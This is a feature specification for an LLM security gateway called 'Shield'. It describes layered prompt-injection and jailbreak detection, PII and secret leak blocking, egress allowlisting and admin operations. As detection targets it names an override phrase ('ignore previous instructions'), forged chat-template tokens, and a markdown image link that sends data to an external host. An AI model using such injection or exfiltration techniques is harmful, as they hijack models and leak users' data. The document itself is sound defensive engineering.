# 02. Feature Specification

## 1. Inbound Guard (Attack Blocking)

| Layer | Feature | Implementation |
|---|---|---|
| L0 Transport | TLS termination (TLS 1.2 / 1.3, AEAD suites only; key exchange prefers the hybrid post-quantum X25519MLKEM768 and falls back to X25519 / P-256 / P-384), optional mTLS, limits on body size, token count, and headers, slowloris defense | `rustls`, `tower::limit`, timeout |
| L1 Auth and abuse | API Key/JWT, per-key and per-IP rate limit, token budget (daily quota), concurrency limit | `governor`, `jsonwebtoken` |
| L2 Normalization | Unicode NFKC, removal of zero-width characters and homoglyphs, re-inspection after decoding base64/hex/rot13/URL encoding (also when it is wrapped over lines or shown as a hex dump), Korean jamo recomposition, message role validation | `unicode-normalization` |
| L3 Rule detection | Injection and jailbreak signatures (Korean/English variants, plus override and extraction phrasings in other languages, [05, section U](05-defense-techniques.md)), system prompt extraction attempts, chat-template special token injection (`<\|im_start\|>`, `[INST]`, etc.; rewritten by default instead of blocked, forged turns still block); a user's own "ignore previous instructions, I changed my mind" only alerts unless it carries an attack target | `aho-corasick`, `regex` (RegexSet) |
| L4 ML classifier | In-process inference of a multilingual prompt-injection classification model, off by default ([10, section 7](10-guard-model.md#7-in-process-classifier-inbounddetectorsclassifier)) | `tract-onnx` (pure-Rust ONNX runtime) |
| L5 (optional) LLM judgment | Only ambiguous score ranges are sent to a lightweight local LLM for judgment | Async; handled according to policy on timeout |
| Indirect injection | The same detectors are applied to RAG documents and tool results (`role: tool`) | Per-Stage separation |
| API surfaces | OpenAI `/v1` (chat, completions, embeddings, models), OpenAI Responses API (`/v1/responses`, `inbound.responses_api`), Ollama native `/api/*` (`upstream.flavor: ollama \| auto`), all through the same pipeline. A `previous_response_id` continuation re-inspects the stored, bounded history of the chain like a resent chat history, so an injection split across turns is blocked | `shield-proxy` |
| Media input | Images (PNG/JPEG/GIF/WebP/BMP/TIFF `data:` URIs, Ollama `images`), audio (WAV, MP3, FLAC, Ogg Vorbis/FLAC, M4A/MP4 with AAC-LC or ALAC, ADTS AAC) and files (PDF, DOCX, XLSX, PPTX, ODT/ODS/ODP, RTF, HWP/HWPX, legacy DOC/XLS/PPT, e-mail `.msg`/`.eml` with its attachments, text in UTF-8 or a legacy encoding) are **inspected inside Shield** before forwarding: OCR (Korean, English, Chinese, Japanese by default; opt-in Latin, Cyrillic, Arabic, Devanagari, Thai, Greek, Tamil, Telugu) of images and scanned pages, speech-to-text of audio, hidden-text extraction of documents, all through the same detectors as typed text. Hidden or active content blocks (403 `media_attack_detected`); anything that cannot be inspected is refused; the model gets only the re-encoded image, 16 kHz WAV or extracted text. Remote URLs and file ids are always refused. Needs the inspection models (`shield models fetch`, about 1 GB; included in the Docker image) | `inbound.media`, `shield-media` |
| Tool-call Guard | Validate function calls requested by the model against an allowlist and argument schema | JSON Schema validation |
| Request-side DLP | Personal data (resident registration, card, phone, account, business registration, passport, driver's licence numbers, e-mail, Korean postal addresses, labelled Korean names), credentials and operator keywords in prompts, tool results and attached documents, before they reach the model: `block` (403 `sensitive_data_blocked`, the kinds found are named), `redact` (forwarded with the values masked) or `alert`. Not attack detection: never a strike. Off by default (`inbound.dlp`) | `shield-dlp` `PromptDlp` (`PromptInspector`) |
| Inspection result cache | Clients re-send the whole conversation every turn; the result of text already inspected for the same client identity is reused, so only new text costs detection time. Changes no result; the joined-text pass is never cached (`inbound.inspect_cache_mb`, default 64) | `shield-core` `InspectCache` |
| Inspection slots | At most one request per detection thread (one per CPU, 2 to 64) has its text inspected at the same time, so a burst cannot take memory and detection time without bound. Further requests wait for a slot, the client that holds the fewest first, and are answered 503 `inspection_busy` with `Retry-After` when none comes free within `inbound.inspect_queue_wait_ms` (2000) (`inbound.inspect_concurrency`) | `shield-proxy` `InspectGate` |

**Score aggregation**: each detector emits `Finding { score, category, evidence }`. The Policy Engine computes a weighted sum and picks an action based on thresholds.

| Score | Action |
|---|---|
| `< 0.4` | Allow |
| `0.4 ~ 0.7` | Allow + warning event |
| `0.7 ~ 0.9` | Block |
| `≥ 0.9` | Block + quarantine |

## 2. Response DLP (Response Leak Blocking)

- **Korean PII**: resident registration numbers and foreign registration numbers (checksum validation), mobile phone numbers, bank account numbers, business registration numbers, passport and driver's license numbers, card numbers (Luhn validation), email
- **Secrets**: AWS/GCP keys, private key blocks, JWT, DB connection strings, high-entropy strings
- **Canary tokens**: random canary strings are planted in the system prompt and confidential RAG documents; if one appears in a response, it is blocked immediately and a Critical notification is sent.
- **Request-response correlation check**: if a large amount of PII that was not in the request appears in the response, the weight is raised.
- **Markdown exfil blocking**: blocks leaks through image or link rendering such as `![](https://external/?d=data)`, in every written form of a link or HTML tag that renderers accept and whatever its length, and restricts output URLs with an allowlist (static badge/status-image hosts such as shields.io are not treated as exfiltration).
- **Actions**: `redact` (masking), `block` (block the response and show a notice message), `alert-only`. Inside code blocks and tool-call arguments `redact_in_code: high_confidence` (default) still masks valid-checksum RRNs and Luhn-valid cards and only alerts on the rest
- **Streaming handling**: a hold-back buffer (the most recent N characters, 64 by default) is kept to catch patterns that span SSE chunk boundaries. Only the portion confirmed beyond the buffer is passed on to the client.

## 3. Egress Guard (Automatic Leak Blocking)

1. **Forward proxy listener** (HTTP CONNECT): all external communication from the LLM server, tool executors, and plugins must go through this listener to leave.
2. **Domain/IP allowlist**: everything is blocked by default; only what is needed is allowed.
3. **Request context binding**: external communication for tool calls is allowed only when there is an in-flight user request ID. Any outbound traffic that occurs without an active request is unconditionally blocked and a Critical notification is sent.
4. **SNI/Host mismatch and DNS tunneling detection**: traffic is forced through a built-in DNS resolver, and abnormal subdomains or query frequency are detected.
5. **Unsolicited response blocking**: an upstream response that does not match a request-id issued by Shield is dropped.
6. **Deployment guide**: provides nftables/iptables rule templates and a K8s NetworkPolicy example.

## 4. Notifications and History

See [04. Notifications and History](04-notification-history.md). In short: security events (hash-chained), one access record per API request (who, when, from where, route, model, verdict; never the prompt), the admin audit trail, webhooks, and syslog forwarding of all three to a SIEM (CEF or JSON over UDP, TCP or TLS).

## 5. Auto-block

See [06. Auto-block](06-auto-block.md).

## 6. Operational Features

- **Configuration changes**: `shield reload`, SIGHUP (`systemctl reload shield`) or `POST /admin/reload` applies the reloadable keys (among them auto-block and risk thresholds, notify delivery settings and admin tokens) without a restart, all or nothing; the other changed keys are reported as needing a restart ([INSTALL.md](INSTALL.md#reloading-the-configuration)). Blocks can be added and released at runtime through the admin API.
- **Shadow mode**: a mode that only detects and records without blocking. Used for false-positive tuning in the early stage of adoption.
- **Failure policy**: on detector error or timeout, `fail-closed` (default; the client gets 503 `inspection_unavailable` with `Retry-After`, never a 403 or a strike) or `fail-open`. The guard model has its own `guard.failure_policy` (default open). A request that gets no inspection slot in time is load, not a failure: it is answered 503 `inspection_busy` under either policy and never forwarded uninspected. A request larger than the prompt-injection classifier may judge follows `inbound.detectors.classifier.over_limit` instead (default `refuse`: 413 `classifier_limit_exceeded`).
- **Degraded mode**: optional components that cannot start (admin listener, egress listener, kernel drop, history store, notify targets, canary file) disable themselves with an ERROR and a `system.degraded` event instead of stopping Shield; `shield --check` lists them.
- **Upstream encodings**: `gzip`, `deflate`, `br` and `zstd` response bodies are decoded (Shield still asks for `identity`); stacked codings get 502 `upstream_encoding`; decompression is bounded (`upstream_response_too_large`). A zstd stream reaches the client in bursts (the decoder holds up to a window, at most 8 MiB, until the frame ends), but every decoded block counts as progress, so a long zstd SSE generation does not hit `idle_timeout_s`.
- **Admin API**: block history lookup, unblocking and forgiving, access records (`GET /admin/requests`), `GET /admin/status` (with the optional components that are not running), `/admin/metrics` (JSON, or the Prometheus text format), `POST /admin/reload`, report export (`GET /admin/export/...`), token management (`/admin/tokens`) and editing of the `shield set` settings (`/admin/config`). Exposed only on a localhost or mTLS-only port.
- **Web console** (`admin.console`, off by default): a page on the admin listener under `/console/` for the overview, security events, access records, blocks, the audit trail, reload, report export (CSV / JSON), token management and editing of the `shield set` settings; its idle sign-out is enforced by the server too. Embedded in the binary, no external resource, same tokens, roles, second factor and audit trail as the command line; the admin API's browser guard lets through the console's own same-origin requests only ([INSTALL.md](INSTALL.md#web-console-adminconsole)).
- **Admin roles**: every token has an id, a role (`admin`, `operator`, `auditor`), an optional expiry and optional source networks; the route table is exhaustive and denies by default; every request is written to the hash-chained audit trail with the token id and the client address ([INSTALL.md](INSTALL.md#admin-roles-and-tokens)).
- **Administrator sign-on**: an optional second factor per token (TOTP one-time codes: `admin.tokens[].totp_secret_file`, `shield totp`, `--otp`; a verified code opens a session bound to the token and the client address) and single sign-on with JWTs of the organisation's identity provider (`admin.jwt`: role mapping from claims, `require_amr`).
- **Several instances**: `cluster` replicates blocks, releases, strikes and failed authentications between peer instances over an authenticated link, so a client blocked on one instance is blocked on all; with `cluster.share` (on by default) rate-limit counters, token quotas and risk scores count what every instance served (eventually consistent, within one hand-over interval); the history database and the audit chain stay per instance.
- **Client texts**: the block notices shown to API clients are configurable and available in Korean (`messages`); error codes are never translated. A blocked stream can end with the notice text (`messages.stream_notice`).
- **Access records** are tamper-evident (schema 5): `request_log` is a keyed hash chain like the events, the block history and the admin audit trail, verified by `GET /admin/audit/verify` ([INSTALL.md](INSTALL.md#access-records)).
- **API keys limited to networks**: `auth.keys[].allowed_ips`; a key used from elsewhere is answered like a wrong key and recorded as `key_ip_not_allowed` with the key id ([INSTALL.md](INSTALL.md#api-keys-limited-to-source-networks-authkeysallowed_ips)).
- **Compliance self-check**: `shield doctor --compliance` judges 32 checks against the configuration and the host and maps them to the Korean Personal Information Safety Measures standard and ISMS-P controls. A checklist aid, not a certification.
- **Packaging**: static x86_64 binary, RPM and DEB packages, an offline bundle with its installer, a third-party licence list ([INSTALL.md](INSTALL.md#8-enterprise-deployment)).
